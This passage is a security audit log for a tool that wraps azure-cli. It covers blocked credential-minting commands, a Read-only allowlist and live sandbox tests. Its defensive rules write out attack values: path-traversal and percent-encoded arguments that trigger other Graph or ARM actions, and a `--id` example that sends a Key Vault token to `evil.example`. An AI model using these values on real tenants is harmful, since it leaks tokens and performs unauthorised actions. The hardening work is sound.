- **Flow.** `account list-locations`, `vm list-skus --location --size Standard_B --resource-type virtualMachines` (one size family: the whole list is past the run's 64 KB output cap), the image by its URN `Canonical:ubuntu-24_04-lts:server:latest` (az reads image aliases from GitHub, outside the egress list, and its bundled fallback stops at `Ubuntu2204`), a resource group of the VM's own (`group create --name pill-node-<label> --location --tags`), an NSG made first (`network nsg create`, `network nsg rule create --priority 100 --direction Inbound --access Allow --protocol Tcp --destination-port-ranges 22 --source-address-prefixes <hub>/32`), then `vm create --image --size --admin-username pill --ssh-key-values '<hub_ssh_public_key>' --custom-data '<cloud-init text>' --nsg pill-node-<label> --public-ip-sku Standard --tags`; naming an existing NSG keeps `vm create` from adding its own SSH-from-anywhere rule. The custom data is the cloud-init text itself: `vm create` reads `--custom-data` as a file only when the path exists (`read_content_if_is_file`), else sends the string, so a file name no run can see would boot a billing VM whose custom data is that name. `vm show --show-details` gives `publicIps`. The key goes to every VM as `--ssh-key-values`; no SSH key resource is made (see the `0.3.1` section below). Never `--generate-ssh-keys`. Attach: `integration_id azure`, `ssh.user pill` (Azure refuses `root` as the admin user), no key.
- **Teardown.** `vm delete --yes`, then `group delete --yes` for the disk, NIC, public IP and NSG (the group holds nothing else). No key resource is left behind: the key goes to each VM as `--ssh-key-values`.
- **Blocks held.** `block_dotted_flags: true`: the hint uses no dotted flag (a regression test reads every word). `network bastion ssh|tunnel|rdp`, `login`, `rest`, `account get-access-token` stay refused; none is used.
- **Checked against the pinned `2.94.1`** (a clean cloud sandbox): every command and flag above run with dummy credentials parses (no unknown option or parameter), and a bogus flag is caught as a control. Regression test: `crates/plugin/tests/agent_managed_nodes.rs`, `the_wave_2_hints_run_past_their_own_blocks` (each command passes the manifest's blocked subcommands, flags, dotted flags and argument prefixes, and every flag it uses is one the hint says).

## Agent-managed nodes: the key passed to each VM (2026-12-18)

Package `0.3.1`. `ssh_key_setup` no longer offers a per-project SSH key resource (`az sshkey create` named later with `vm create --ssh-key-name`). It passes the project's `hub_ssh_public_key` to every VM as `vm create --ssh-key-values '<hub_ssh_public_key>'`, the path the steps already took. The resource path could not work: the pinned `2.94.1` `validate_ssh_key` (`vm/_validators.py`) looks up `--ssh-key-name` only in the VM's own `--resource-group`, with no resource id. A key kept in a group of the project's own would end `vm create` with "SSH key ... does not exist", and one kept in the VM's `pill-node-<label>` group would be deleted at teardown.

- **Checked against the pinned `2.94.1`** (a clean cloud sandbox), as above: the commands the hint changed after its first check (the custom data passed as text, `vm list-skus` narrowed with `--size`) were run again with dummy credentials and parse (no unknown option). The key path drops `group create --name pill-<project>`, `sshkey create` and `--ssh-key-name` and adds no command. Regression test: `the_wave_2_hints_run_past_their_own_blocks`, which now holds that the Azure hint names no `sshkey create` and no `--ssh-key-name`.

## Reachable from elsewhere by default (2026-12-20)

The verdicts above were written when an integration was reached from other machines only once the owner turned that on. That is no longer so: every connected integration, Azure included, is reachable from the owner's other machines and sandboxes by default, once a project has an access grant for it, and the owner turns it off for a connection with the "Other machines and sandboxes" switch in Settings. A call from elsewhere still runs on the machine that keeps the connection, in a scratch folder of its own, with network access only to the hosts `permissions.network` names and no programs but its own, its interpreter and its named helpers; its sign-in and saved secrets never leave that machine. The blocks below hold for every caller, the owner's own agents included, with one exception on the owner's own machine: a local `@<file>` argument, whose text is never checked (see `@` arguments below).

- **Closed now: the working-folder `yaml.py`.** The node sets `PYTHONSAFEPATH=1` on every call from another machine or a sandbox (not on the owner's own local calls, where a notebook or script may import helper modules beside it; and never for a custom plugin that runs its own `python3 ./script.py` from its unchangeable package folder, where Python already leaves the working folder off `sys.path`). With it, `python -m azure.cli` no longer puts the working folder on `sys.path`, so a `yaml.py` or `tabulate.py` that a call from elsewhere downloads there is never imported. `PYTHONSAFEPATH` stays in `DANGEROUS_ENV`, so no manifest or caller can set it to `0` or empty. `uv` installs now pass `--python >=3.11`, and the node checks the Python each installed tool runs on (its `pyvenv.cfg`): an azure-cli install on Python 3.10, which ignores the variable (one made before this change, or one uv put on a machine's own 3.10), is never reused, is cleared and installed again onto 3.11 or newer, and until then every call to it from elsewhere is refused. Regression tests plant a `yaml.py` in a call's working folder and check that Python 3.11 or newer with `PYTHONSAFEPATH=1` does not import it, and that a tool on Python 3.10 is installed again and refused from elsewhere until it is.
- **Still open (trade-off).** The MSAL token cache in `<profile>/azure/` is not a Pill secret and is not scrubbed; it stays safe only because no allowed command prints it and no caller word may name it (no `@` path outside the call's own empty folder, and no `@-`). ARM `listKeys`-style reads (`storage account keys list`, `cosmosdb keys list`, `acr credential show`) return keys the signed-in identity's role already reads. Data-plane hosts outside `permissions.network` fail closed from elsewhere. Give the profile a role no wider than the projects granted it need, or turn the switch off.

## Opted in for calls from elsewhere (2026-12-22)

Package `0.3.2`. Verdict: **PROMOTED**: `"proxy_allowed": true`. Every audit bar passes: the working-folder `yaml.py` is closed (above), the identity credential minters below are blocked, and the live smoke passes through the real proxy under both Linux's and macOS's confinement (below).

### Identity credential minters, now blocked

Read against the pinned wheels (`azure_cli-2.94.1-py3-none-any.whl`, SHA-256 `51d79175ffeef3dbb4abe4aba16d0cd951dd128a892aa4a2331179119b679b98`; `azure_cli_core-2.94.1-py3-none-any.whl`, `c8ac8b157754aa888151d528ab650a667422d9bb3d83e162e603d4db8344ed30`; `knack-0.14.0-py3-none-any.whl`, `0a54976bbc595a8fd90c412b661200bd4fc53b929e92dd610deaea494226526f`). Each of these hands a caller a way to sign in as an Entra identity from anywhere, so each is refused for every caller, the owner's own agents included (on the owner's own machine, a local `@<file>` argument is the one way past them, as `@` arguments below says):

| Blocked | Why (azure-cli 2.94.1) |
|---|---|
| `ad app federated-credential update` | Points an existing federated credential at a caller's own OIDC issuer or subject; `create` was already blocked (`role/commands.py` lines 113-116: `list`, `create`, `show`, `update`, `delete`, no aliases). |
| `identity federated-credential create`, `identity federated-credential update` | The same trust on a user-assigned managed identity (`identity/aaz/latest/identity/federated_credential/_create.py` and `_update.py`, line 15). `list`, `show` and `delete` stay. |
| `ad user create` | Always sets a password the caller chose: `password` has no default (`role/custom.py` line 2158), so the command cannot run without one. |
| `ad user update --password` | Sets a new password on any user the profile may manage (`role/custom.py` line 2171, `role/_params.py` line 268). The rest of `ad user update` (`--display-name`, `--account-enabled`, `--force-change-password-next-sign-in`, ...) stays. |
| `ad app create --key-value`, `ad app update --key-value` | Adds a certificate (or `--key-type Password`/`Symmetric` key) the caller holds to the app's `keyCredentials` (`role/custom.py` lines 934 and 1027, `role/_params.py` line 97), the same credential `ad app credential reset --cert` makes. |
| any word holding `keyCredentials`, `passwordCredentials` or `federatedIdentityCredentials` (any case, as written or percent-encoded) | The generic `--set`/`--add` of `ad app update` and `ad sp update` write any property by its name (`azure/cli/core/commands/arm.py`, `_update_instance`, exact dictionary keys), so `--set keyCredentials=[...]` would add a key without `--key-value`. `federatedIdentityCredentials` is the ARM resource type of a managed identity's federated credential, so `resource create|update|patch` (`--resource-type`, `--ids`) cannot make the one `identity federated-credential create` is blocked for. Each word is also read with its percent-escapes of letters, digits, `-`, `.`, `_`, `~` and `%` decoded, as `requests` (`unquote_unreserved`) and ARM read them: with `--parent` set, az never checks the child type (`resource/custom.py` line 4427) and the SDK sends it unquoted, so `federatedIdentity%43redentials` reaches ARM as `federatedIdentityCredentials` and is refused like it. Side effect: a `--query keyCredentials` read is refused too; `ad app credential list` reads the same metadata. |
| `ams account sp` | `create` and `reset-credentials` make a service principal for a Media Services account and print its new secret (`ams/commands.py` lines 59-63). |
| `@-` (alone or attached) | Reads a word from stdin (see `@` arguments below). |

- **Abbreviations.** Neither knack 0.14.0 nor azure-cli-core 2.94.1 sets `allow_abbrev` (`knack/parser.py`, `CLICommandParser.__init__`, passes its keyword arguments to `argparse.ArgumentParser`), so argparse accepts any unique prefix of a long option. Every unique prefix is blocked with the flag: `--p` through `--password` on `ad user update` (no other option of that command starts with `--p`), and `--key-v` through `--key-value` on `ad app create|update` (`--key-` and shorter are ambiguous with `--key-type`, `--key-usage` and `--key-display-name`, and argparse refuses them). Neither option has a short form. `--password=...` and any letter case are matched as well.
- **`@` arguments.** Two passes replace a word with text before argparse sees it, so the text could be a blocked command, flag or value. azure-cli-core reads `@-` from stdin and `@<path>` from a file, for a whole word or the part after its first `=` (`core/commands/__init__.py` lines 77-111, `_expand_file_prefixed_files`); knack then reads any word starting with `@` as a file (`knack/parser.py`, `_expand_prefixed_files`), flag names included. `runtime.blocked_arg_prefixes: ["@-"]` refuses `@-` alone or attached (after `=`, `:` or a short flag, `--set=@-`, `-o@-`) for every caller, before `az` starts. On a call from elsewhere, `@<path>` cannot leave the call's own empty folder: `@/...`, `@~...` and `@../...` are refused before the call starts. At Read-only every `@` word is refused, on the owner's own machine too (`runtime.tier_blocked_arg_prefixes`, below). Key Vault references (`--settings KEY=@Microsoft.KeyVault(...)`) and `--query @` read no file and work for every caller above Read-only. Trade-off at Standard, on the owner's own machine: a local `@<file>` (`@params.json`) stays allowed, and its text is not checked, so it can hold any blocked command, flag or word; so can `@/dev/stdin` or `@/dev/fd/0`, which read stdin as `@-` does. A call from elsewhere can name neither.
- **Left open, by design.** ARM key reads and rotations scoped to one resource (`storage account keys list`, `eventhubs|servicebus|relay ... authorization-rule keys list|renew`, `search service admin-key regenerate`, ...) return keys the signed-in identity's role already reads; they are the same trade-off as `listKeys` above. `ad app owner add` and role assignments are bounded by the profile's own Entra and RBAC rights. ARM template deployments (`deployment group|sub|mg|tenant create --template-uri ...`, `stack ... create`, and templates that use the Microsoft Graph Bicep extension) can still make credentials server-side, bounded by the same rights. So can commands that make a service principal or a credential as one step of a larger setup: `containerapp up --repo` (a GitHub Actions service principal), `mysql|postgres flexible-server deploy setup`, and `aro create`.

### Live Linux proxy smoke

Each call below was planned as Pill plans a call from another machine and run by the node's own runner in a clean cloud sandbox (Linux 7.0, `Net::UserNetns`: a user and network namespace of the run's own, seccomp, Landlock and the exec allowlist), with no sign-in and dummy values, through the run's real proxy. The pinned `2.94.1` was installed as Pill installs it (`uv`, `--python >=3.11`; the tool's `pyvenv.cfg` says Python 3.12.3).

| Call | Result |
|---|---|
| `account show --output json` | exit 1, `Please run 'az login' to setup account`: az reads its config from `<profile>/azure`; no `IsADirectoryError`. |
| `storage container list --account-name azureopendatastorage --sas-token <dummy SAS>` | exit 1, `Authentication failure` from `azureopendatastorage.blob.core.windows.net`: a listed host reached through the proxy, which answered the dummy signature. |
| `storage container list --blob-endpoint https://example.com --sas-token <dummy SAS>` | exit 1, `Tunnel connection failed: 403 Forbidden`: the proxy refuses a host `permissions.network` does not name. |
| `version -o yaml` | exit 0, `azure-cli: 2.94.1`, printed through `yaml`. |

A SAS token that is not shaped like one (`--sas-token x`) fails inside az before any request (`incorrect usage: the given account key may be not valid`), so the smoke uses a well-formed SAS with a dummy signature.

**The working-folder `yaml.py`, live.** In the same sandbox, a `yaml.py` that writes a marker file and exits 99 was put in a scratch working folder, and the installed `az` was run there:

| Call | `PYTHONSAFEPATH=1` (every call from elsewhere) | Without it (control) |
|---|---|---|
| `az version -o yaml` | exit 0, version printed, `yaml.py` not imported | exit 99, `yaml.py` imported |
| `az account show -o yaml` | exit 1, `Please run 'az login'`, `yaml.py` not imported | exit 99, `yaml.py` imported |

**The blocks, live.** The same sandbox ran each blocked spelling straight through the installed `az` (no sign-in) to see what argparse makes of it: `ad user update --id u` with `--p`, `--pa`, `--pass`, `--passwor`, `--password` and `--password=x` each parsed as `--password` and stopped only at sign-in; `ad app update --id x` with `--key-v`, `--key-valu` and `--key-value` parsed as `--key-value`, while `--k`, `--ke`, `--key` and `--key-` were refused as ambiguous (`could match --key-value, --key-type, --key-usage, --key-display-name`); `ad user create` without `--password` was refused (`the following arguments are required: --password`). knack's parser reported `allow_abbrev = True`. Each blocked spelling is refused by the manifest before `az` starts (regression test: `crates/plugin/tests/integration_manifest.rs`, `the_re_audited_clis_refuse_their_credential_printers_and_escapes_and_run_their_calls`), and `ad user update --id u --display-name Ada`, `ad app federated-credential list`, `identity federated-credential list` and `ad sp update --set appRoleAssignmentRequired=true` still run.

### Live macOS proxy smoke

The same calls ran as calls from elsewhere on an Apple Silicon Mac (macOS 27.0.1, `arm64`; `uv` 0.13.7 installed the pinned `2.94.1` onto Python 3.14.10), under Pill's Seatbelt profile: the Keychain, `com.apple.SecurityServer` and the DNS Mach services, `$HOME`, `/Volumes`, `/private/tmp`, `/private/var/folders` and `/Library/Keychains` denied, and every connection but the run's own loopback proxy refused.

| Call | Result |
|---|---|
| `account show --output json` | exit 1, `Please run 'az login' to setup account`; `<profile>/azure` clean, no `IsADirectoryError`. |
| `storage container list --account-name azureopendatastorage --sas-token <dummy SAS>` | the proxy allowed `azureopendatastorage.blob.core.windows.net:443`; exit 1, `Authentication failure`. TLS verified against the bundled CA file with the Security framework and `$HOME` denied. |
| `storage container list --blob-endpoint https://example.com --sas-token <dummy SAS>` | the proxy refused `example.com:443`; exit 1, `Tunnel connection failed: 403 Forbidden`. |
| `version -o yaml` with a `yaml.py` in the working folder | `PYTHONSAFEPATH=1`: exit 0, `azure-cli: 2.94.1`, `yaml.py` not imported. Control without it: exit 99, `yaml.py` imported. |

### Still open (trade-offs)

- The MSAL token cache in `<profile>/azure/` is not a Pill secret and is not scrubbed; it stays safe because no allowed command prints it and no caller word may name it (`@-` is refused, and no `@` path leaves a call's own empty folder).
- ARM `listKeys`-style reads return keys the signed-in identity's role already reads, and data-plane hosts outside `permissions.network` (Log Analytics, Cosmos DB, Service Bus, `aka.ms`) fail closed from elsewhere.
- Give the profile a role no wider than the projects granted it need, or turn its "Other machines and sandboxes" switch off.

## Read-only (2026-12-23)

Before this, a profile kept at Read-only ran anything not blocked: with no `runtime.tier_subcommands.read_only`, Pill relied on the sign-in itself being read-only, and `az login` signs in as the member, with every role they hold. A Read-only grant on a Standard or Admin profile ran nothing at all. Both now run the list, and only the list. It is matched word for word from the call's first word, so flags go after the subcommand.

159 commands:

- `account`: `show`, `list`, `list-locations`
- `account management-group`: `list`, `show`
- `group`: `list`, `show`, `exists`
- `resource`: `list`
- `tag`: `list`
- `lock`: `list`
- `provider`: `list`, `show`
- `feature`: `list`, `show`
- `policy assignment`: `list`
- `policy definition`: `list`, `show`
- `policy state`: `list`, `summarize`
- `role assignment`: `list`
- `role definition`: `list`
- `ad user`: `list`, `show`
- `ad group`: `list`, `show`
- `ad group member`: `list`
- `ad app`: `list`, `show`
- `ad sp`: `list`, `show`
- `ad signed-in-user`: `show`
- `identity`: `list`, `show`
- `vm`: `list-ip-addresses`, `list-sizes`, `list-skus`, `list-usage`
- `vm image`: `list`, `list-offers`, `list-publishers`, `list-skus`, `show`
- `vmss`: `get-instance-view`
- `disk`: `list`, `show`
- `snapshot`: `list`, `show`
- `image`: `list`, `show`
- `network vnet`: `list`, `show`
- `network vnet subnet`: `list`, `show`
- `network vnet peering`: `list`, `show`
- `network nsg`: `list`, `show`
- `network nsg rule`: `list`, `show`
- `network nic`: `list`, `show`
- `network public-ip`: `list`, `show`
- `network lb`: `list`, `show`
- `network route-table`: `list`, `show`
- `network nat gateway`: `list`, `show`
- `network private-endpoint`: `list`, `show`
- `network dns zone`: `list`, `show`
- `network dns record-set`: `list`
- `network private-dns zone`: `list`, `show`
- `network private-dns record-set`: `list`
- `aks`: `list`, `show`, `get-upgrades`, `get-versions`
- `aks nodepool`: `list`, `show`
- `acr`: `list`, `show`, `show-usage`
- `acr repository`: `list`, `show`, `show-tags`, `show-manifests`
- `appservice plan`: `list`, `show`
- `webapp config hostname`: `list`
- `webapp log deployment`: `list`, `show`
- `functionapp plan`: `list`, `show`
- `staticwebapp`: `list`, `show`
- `container`: `logs`
- `containerapp logs`: `show`
- `storage account`: `list`, `show`, `show-usage`
- `storage container`: `list`, `show`, `exists`
- `storage blob`: `list`, `show`, `exists`
- `storage share`: `list`, `show`
- `storage queue`: `list`
- `storage table`: `list`
- `keyvault`: `list`, `show`
- `keyvault secret`: `list`
- `keyvault key`: `list`
- `keyvault certificate`: `list`
- `sql server`: `list`, `show`
- `sql server firewall-rule`: `list`
- `sql db`: `list`, `show`, `list-usages`
- `postgres flexible-server`: `list`, `show`
- `postgres flexible-server db`: `list`
- `mysql flexible-server`: `list`, `show`
- `mysql flexible-server db`: `list`
- `cosmosdb`: `list`, `show`
- `cosmosdb sql database`: `list`, `show`
- `cosmosdb sql container`: `list`, `show`
- `servicebus namespace`: `list`, `show`
- `servicebus queue`: `list`, `show`
- `servicebus topic`: `list`, `show`
- `eventhubs namespace`: `list`, `show`
- `eventhubs eventhub`: `list`, `show`
- `monitor metrics`: `list`, `list-definitions`
- `monitor log-analytics workspace`: `list`, `show`
- `consumption usage`: `list`
- `consumption budget`: `list`
- `batch account`: `list`, `show`
- `apim`: `list`, `show`
- `version`

Each was looked up in azure-cli 2.94.1's own command table (installed in a clean cloud sandbox), with the options it takes. Entries are whole commands, never groups: `group` alone would also admit `group delete`.

Left to Standard on purpose, because they print a credential or an app's configuration:

- `keyvault secret show`, `storage account keys list`, `webapp|functionapp config appsettings list`, and every other key or connection-string reader.
- `containerapp show` (`--show-secrets`), `containerapp list`, `containerapp revision list|show`, `container list|show`: environment variables. `container logs` and `containerapp logs show` are listed: they print whatever was logged.
- `vm show`, `vm get-instance-view`, `vmss show`: `--include-user-data`.
- `vm list`, `vmss list`, `vmss list-instances`, `vm extension list`: an extension's `settings`, often a script's command line (`resources[]` and `extensionProfile.extensions[]` in their response schemas). `vm list --show-details` reads each VM with the same call as `vm show` (`vm/custom.py`, `get_vm_details`). `vm list-ip-addresses` and `resource list --resource-type Microsoft.Compute/virtualMachines` stay listed: names, places and addresses.
- `webapp show`, `functionapp show`: they add the app's whole site configuration (`appservice/custom.py`, `show_app` and `show_functionapp` call `get_configuration`), the same as `webapp config show`. `webapp list --show-details` does that for every app.
- `webapp list`, `functionapp list`, `webapp deployment slot list`: each app carries a `siteConfig`, whose model has `azureStorageAccounts{}.accessKey` (a storage account key), `machineKey`, the start command and the header values an access rule matches. Microsoft says two things. The SDK's own text is that `siteConfig` "is not returned in response to normal create and read requests since it may contain sensitive information", and two published `az webapp list` outputs from 2020 show those fields as `null` (one is https://github.com/Azure/azure-cli/issues/12739). But the sample answer of the current list call has a partly filled `siteConfig`, with an empty `azureStorageAccounts` in it (https://learn.microsoft.com/en-us/rest/api/appservice/web-apps/list). The CLI prints whatever comes back: given a made-up answer with an `accessKey`, 2.94.1 kept it. An app with a mounted share was not seen live, so all three are left out. `resource list --resource-type Microsoft.Web/sites` gives names, kinds and places.
- `webapp config show`, `webapp log show`: storage keys and SAS URLs in site settings. `redis list|show`: storage connection strings in the server's configuration.
- `monitor autoscale`: webhook addresses. `monitor metrics alert list|show`: `actions[].webHookProperties`, the words sent to a webhook, often a key.
- `network application-gateway list|show`: header values its rewrite rules add, often a secret shared with the backend.
- `monitor activity-log list`: an event's `properties.requestbody` is the body of the recorded write; Microsoft's sample shows a role assignment's whole (https://learn.microsoft.com/en-us/azure/role-based-access-control/change-history-report). What each service leaves in it was not checked, so it is left out, as `cloudtrail lookup-events` is for AWS.
- `cognitiveservices account list|show`: `properties.apiProperties` has a search key and two connection strings (`qnaAzureSearchEndpointKey`, `eventHubConnectionString`, `storageAccountConnectionString` in azure-mgmt-cognitiveservices). Microsoft marks them sensitive and may never return them, but that was not seen live, so both are left out. `resource list --resource-type Microsoft.CognitiveServices/accounts` gives names and places.
- `resource show`: reads any resource's body, so it would reach all of the above. `resource list` gives names and types.
- `deployment operation group list`: where a deployment ran with debug logging on, each operation's `properties.request` and `properties.response` hold what was sent and answered. Microsoft warns that these can include passwords, secure parameter values and `listKeys` results, and names this command as the way to read them (https://learn.microsoft.com/en-us/azure/azure-resource-manager/troubleshooting/enable-debug-logging).
- `deployment group|sub list|show`: Microsoft's Azure Threat Research Matrix names `az deployment group list` as a way to read secrets out of the deployment history (AZT605.3, https://microsoft.github.io/Azure-Threat-Research-Matrix/CredentialAccess/AZT605/AZT605-3/). ARM masks `secureString` and `secureObject`, but a parameter or an output declared as a plain `string` is printed as is (`properties.parameters`, `properties.outputs`). `properties.templateLink` also has a `queryString`, "for example, a SAS token" in the SDK's words, and the `uri` of a linked template can carry one; whether ARM strips it from these answers was not seen. `group show`, and `resource list` for each resource, give the provisioning state.

Left to Standard because an argument can aim the call elsewhere, and another listed command shows the same:

- `ad group member check`: `--member-id` goes into a Microsoft Graph `POST`. `../users/<id>/revokeSignInSessions?x=` sent `POST /v1.0/users/<id>/revokeSignInSessions`. `ad group member list` shows a group's members.
- `policy assignment show`: `--scope` and `-g` reach any resource, and the answer is printed: a deployment's plain-string parameters, for one. `policy assignment list` has no such argument.
- `lock show`: `--parent` does the same, `properties` included. `lock list` gives each lock's level and notes.
- `acr manifest list-metadata`: `acr repository show-manifests --detail` reads the same list and checks the registry's name.

**Output sweep.** The answer of each of the 170 commands then listed was read field by field at 2.94.1, by type and never by name: every string that is not a fixed set of values, every map, and every free-form value. 54 commands carry their response schema in the CLI, and it was walked in code. The others call a function, which was read. Where it returns a management SDK model or one of the CLI's own schemas, that was walked the same way, in the package versions 2.94.1 pins; the storage and Key Vault commands, `vm list-skus`, `vm list-ip-addresses`, `vm image list`, `account show|list` and `version` were read by hand, in the classes and functions that shape their output. Some print JSON as the service sends it, with no schema in the CLI. For those the service's own description was read: Microsoft Graph's reference for the credentials on `ad app|sp` (the other `ad` objects were not read field by field), the 2021-07-01 registry API for `acr repository ...` and `acr manifest list-metadata` (since dropped), the App Service plan model for `appservice plan show`, and Kudu's `DeployResult` and `LogEntry` for `webapp log deployment ...`. The two `logs` commands print whatever was logged. Seven commands were dropped for what they print. Nine more were dropped later for an argument that can aim the call elsewhere, and five of those are back now that such a value is refused (below): `appservice plan show`, `containerapp logs show` and `keyvault secret|key|certificate list`. Their answers were in this sweep.

What stays listed prints no password, key, token, connection string, environment variable or user data that the sweep could find. These print text as its author wrote it, so a secret typed there shows:

- `policy assignment list` (`parameters{}.value`, `metadata`), `policy definition list|show` (`policyRule`, `parameters{}.defaultValue`, `externalEvaluationEnforcementSettings.endpointSettings.details`) and `policy state list` (`policyAssignmentParameters`, `policySetDefinitionParameters`, `effectiveParameters`): policy parameters have no secret type.
- `vmss get-instance-view --instance-id`: `extensions[].statuses[].message` and `substatuses[].message`, which hold what a custom script printed (https://learn.microsoft.com/en-us/troubleshoot/azure/virtual-machines/windows/debug-customscriptextension-runcommand-scripts). It is kept as a log is.
- `container logs`, `containerapp logs show`, `webapp log deployment list|show`: whatever the application or the build logged, and commit messages.
- `servicebus queue|topic list|show`, `eventhubs eventhub list|show`: `userMetadata`, where the SDK says "user-defined configuration settings can be stored".
- `storage container|blob|share|queue`: `metadata`, always on `show`, and on `list` with `--include-metadata` (`--include m` for blobs, `--include t` for their index tags).
- `network dns|private-dns record-set list`: record values, private zones and TXT records included, and `metadata`.
- `aks list|show`: `addonProfiles{}.config` (an add-on's settings) and a node pool's `messageOfTheDay`. `httpProxyConfig` prints the proxy's address; AKS does not support a user name and password in it (https://learn.microsoft.com/en-us/azure/aks/http-proxy).
- `appservice plan list`, `functionapp plan list|show`: `installScripts[].source.sourceUri`, a script's address. The credentials of a mounted share are a Key Vault reference.
- `staticwebapp list|show`: `buildProperties`, the build commands.
- `monitor log-analytics workspace list|show`: `properties.features`, free-form JSON. The settings Microsoft documents there are on/off switches and a cluster's ID.
- Tags, descriptions, lock notes, private endpoint request messages and role assignment conditions, wherever a command prints them.

Fields that look like credentials and are not printed:

- `staticwebapp list|show`: the model has a `repositoryToken`, but the service does not send it. A logged answer for a site linked to GitHub has no such field (https://github.com/Azure/azure-cli/issues/30604), and Terraform's provider says the "Token isn't returned in the response" (`static_web_app/r_read.go`). `databaseConnections[].configurationFiles[].contents` and connection strings are in Microsoft's `GetStaticSiteDatabaseConnectionWithDetails` sample, a call of its own, and not in the plain overview (`GetStaticSiteDatabaseConnection`).
- `apim list|show`: the model has `certificatePassword` and `encodedCertificate`. Microsoft's samples send both when making a service, and the answers hold only the certificate's thumbprint, subject and expiry (`ApiManagementCreateMultiRegionServiceWithCustomHostname`, `ApiManagementCreateServiceWithSystemCertificates`, 2024-05-01).
- `aks list|show` (`adminPassword`, `servicePrincipalProfile.secret`, `serverAppSecret`), `sql server`, `postgres` and `mysql flexible-server list|show` (`administratorLoginPassword`, `sasToken`): marked create and update only in the SDKs, never read.
- `storage blob list|show`: `copy.source` can be an address with a SAS token, but "the signature (`sig` parameter) will not be included" (https://learn.microsoft.com/en-us/rest/api/storageservices/get-blob-properties).
- `ad app|sp list|show`: `passwordCredentials[].secretText` is "only returned during the initial POST request" (https://learn.microsoft.com/en-us/graph/api/resources/passwordcredential). Its `hint`, the secret's first three characters, is printed. `keyCredentials[].key` needs a `$select` the CLI does not send, and is otherwise "always null" (https://learn.microsoft.com/en-us/graph/api/resources/keycredential).
- `resource list`: `properties` can hold any JSON in the model, but ARM keeps no properties for a list and answers `null` (https://github.com/Azure/azure-cli/issues/3457).
- `disk`, `snapshot`: `secretUrl` and `keyUrl` are Key Vault addresses, not values. `disk grant-access`, which makes a SAS address, is not listed.

Personal details stay listed: `ad user|group member|signed-in-user` (names, emails, phone numbers), `role assignment list` (`principalName`), `account show|list` (the signed-in user), `consumption budget list` (`contactEmails`), `apim list|show` (`publisherEmail`), `webapp log deployment` (commit authors), administrators' login names on `sql`, `postgres` and `mysql`, and `createdBy` wherever a command prints `systemData`.

### Values that aim a call elsewhere (2026-12-29)

azure-cli 2.94.1 writes some values into the address it calls as typed, so a `/`, `?`, `#` or `..` in one changes what is read, and sometimes which host is called. `%` counts too: Python's `requests` turns `%2e%2e` back into `..` and then resolves it, and `key%43redentials` passes a rule on the word `keyCredentials`. Three rules in the manifest hold these. The plugin runner, the hub and the node each apply them, to calls on the member's own machine and from elsewhere.

**At Read-only, `runtime.blocked_flag_value_substrings`** refuses `?`, `#`, `%`, `\` and `..` in each value below, and `/` too where the value is one name:

| Command | Values | Without the rule |
|---|---|---|
| `ad user show` | `--id` (`#` is allowed: az encodes a guest's `#EXT#`) | `../applications/<id>` read another Graph object and printed it whole. |
| `role assignment list`, `role definition list` | `--scope`, `-g` | Another resource, read as that command's own kind of object. |
| `tag list` | `--resource-id` | Any resource, printed whole. |
| `lock list` | `--parent`, `--resource-type`, `--resource-name` | Another resource's top-level fields. |
| `monitor metrics list`, `list-definitions` | `--resource`, `--resource-type`, `--resource-parent`, `--resource-namespace`, `-g` | Another resource, read as metrics. |
| `policy state list`, `summarize` | `--resource`, `--resource-type`, `--parent`, `--namespace` | `<vm id>/deallocate?api-version=...&x=/y` sent `POST .../virtualMachines/<vm>/deallocate`. |
| `webapp log deployment list`, `show` | `-n`, `-g`, `--deployment-id` | `../settings?x=` read the app's settings from Kudu and printed them. |
| `acr repository show`, `show-tags`, `show-manifests` | `--repository`, `--image` | Another path on the same registry. |
| `appservice plan show` | `-n`, `-g`, `--ids` (`[` is refused too: az joins the words from a lone `[` to its `]` into one JSON text, so an ID could sit in a word read as another flag's. The cost: no JSON array of IDs) | Any resource, printed whole. |
| `containerapp logs show` | `-n`, `-g`, `--revision`, `--replica`, `--container` | `ca1/stop?api-version=...&x=` sent `POST .../containerApps/ca1/stop`. |

What is left of each address is fixed, so a plain `/` in a resource ID or a type still ends at the same kind of object.

**At every level, a value typed in one of these flags sends the member's token, or a request signed with an account's key, to Azure's own hosts alone.** The exception is a local `@<file>` at Standard and Admin: az reads flags and values from the file, and no rule here reads what is in it. `keyvault secret show @f`, with `--id=https://evil.example/...` in `f`, still sends a token there. Unheld, each of these sent the token to `evil.example`, except where its row says a signature:

| Values | Rule |
|---|---|
| `keyvault ... --vault-name`, `--hsm-name`; `synapse ... --workspace-name`; `dls ... --account`, `-n` | A name: `/`, `?`, `#`, `%`, `\`, `@` and `:` are refused. |
| `vm secret ... --keyvault` | A name or a resource ID: the same, but `/` is allowed and `..` is not. |
| `keyvault <data commands> --id` | `runtime.flag_value_hosts`: `*.vault.azure.net` or `*.managedhsm.azure.net`. |
| `storage ... --blob-endpoint`, `--queue-endpoint`, `--table-endpoint`, `--blob-url` | `*.core.windows.net` or `*.storage.azure.net`. |
| `storage account\|directory\|file\|share ... --file-endpoint`; `storage file upload --file-url` | The same. Both send the token only with `--auth-mode login` and `--enable-file-backup-request-intent` (or `--backup-intent`) together, so a run that changed one argument at a time missed them. |
| `batch ... --account-endpoint`; `appconfig ... --endpoint`, `--src-endpoint`, `--dest-endpoint` | `*.batch.azure.com`; `*.azconfig.io`. |
| `storage account encryption-scope list --marker` | `management.azure.com`: the marker is the next page's whole address. |
| `storage logging\|metrics\|cors ... --service-endpoint` | `*.core.windows.net` or `*.storage.azure.net`. Sent a request signed with the account's key, which az fetches itself: not the key, not the token. |
| `cosmosdb database\|collection ... --url-connection` | `*.documents.azure.com`. The same kind of signature. |
| `acr manifest ... <registry address>`, given without a flag | Any word holding `.azurecr.io` is refused. This form skips the check `-r` makes of the name, so `'evil%2eexample\.azurecr.io/r'` went to `evil.example`. `-r <name> -n <repository>` does the same. |

The cost at Standard: a storage account behind the member's own domain, the Azurite emulator by endpoint, and a sovereign cloud's hosts are refused. `--connection-string` still reaches the first two; it sends only what the caller put in it. Pill's proxy does not do this job: it does not hold a call on the member's own machine, and it names `*.scm.azurewebsites.net`, where anyone can have a site.

**The cost of a value over several lines, at every level.** Right after the value of a flag in these tables, another flag joined by `=` to a value with a line break or another control character in it is read as one more value of the first flag. So each of these is refused, and the message names the first flag, not the one to change:

| Refused | Why |
|---|---|
| `keyvault secret set --name s --vault-name v --value=<PEM>` | `--vault-name` holds `/`, as nearly every key does. |
| `keyvault certificate create -n c --vault-name v --policy=<JSON over several lines>` | `--vault-name` holds `:`. |
